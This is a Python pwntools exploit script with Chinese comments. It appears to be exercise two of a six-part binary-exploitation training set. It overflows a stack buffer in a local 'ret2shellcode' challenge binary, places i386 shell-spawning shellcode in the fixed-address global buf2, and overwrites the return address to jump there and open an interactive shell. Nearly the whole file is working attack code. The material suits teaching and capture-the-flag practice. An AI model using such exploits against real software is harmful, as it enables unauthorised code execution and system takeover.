#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
exp_ret2shellcode.py —— 第 2 题：把自写 shellcode 写进可执行区，再 ret 过去

难点：NX 关闭时栈/数据段可执行，但"可执行"还不够，必须知道地址。
      本题程序自己把输入 strncpy 到全局 buf2，而 buf2 的地址在非 PIE
      二进制里是编译期常量 —— 这正是可以 ret 过去的原因。

栈布局：
    [ 100 字节 s ][ 填充 ][ saved ebp ][ ret -> &buf2 ]
    而 s 的前 100 字节会被 strncpy 原样搬到 buf2
"""
import sys
from common_rop import *

banner("[2/6] ret2shellcode —— 自己种 shellcode，然后 ret 过去")

BIN = target("ret2shellcode")
elf = ELF(BIN, checksec=False)

print(f"[*] 目标二进制 : {BIN}")
print(f"[*] 保护情况   : {elf.checksec()}")
print(f"[*] NX          : {'关闭（可执行栈/数据段）' if not elf.nx else '开启'}")

# --- 1. 目标区域 ----------------------------------------------------------
buf2 = elf.symbols["buf2"]
print(f"[*] buf2       = {hx(buf2)}  (全局 .bss，非 PIE 故地址固定)")

# --- 2. 量偏移 ------------------------------------------------------------
off = pad(elf, "vuln", "gets")
print(f"[*] ebp - s    = {hx(off)}")

# --- 3. shellcode ---------------------------------------------------------
shellcode = asm(shellcraft.i386.linux.sh())
print(f"[*] shellcode 长度 = {len(shellcode)} 字节")
print(f"[*] shellcode  = {shellcode.hex()}")

assert len(shellcode) <= off, "shellcode 必须塞得进 s，否则会被 strncpy 截断"

# --- 4. 组装 --------------------------------------------------------------
payload = shellcode.ljust(off + 4, b"\x90") + p32(buf2)
print(f"[*] payload 长度 = {len(payload)}（shellcode 用 NOP 补齐到 {off+4}，再接 &buf2）")

io = process(BIN)
print(io.recvline().decode(errors="replace").strip())
deliver(io, payload)
interactive_or_exit(io, sys.argv)
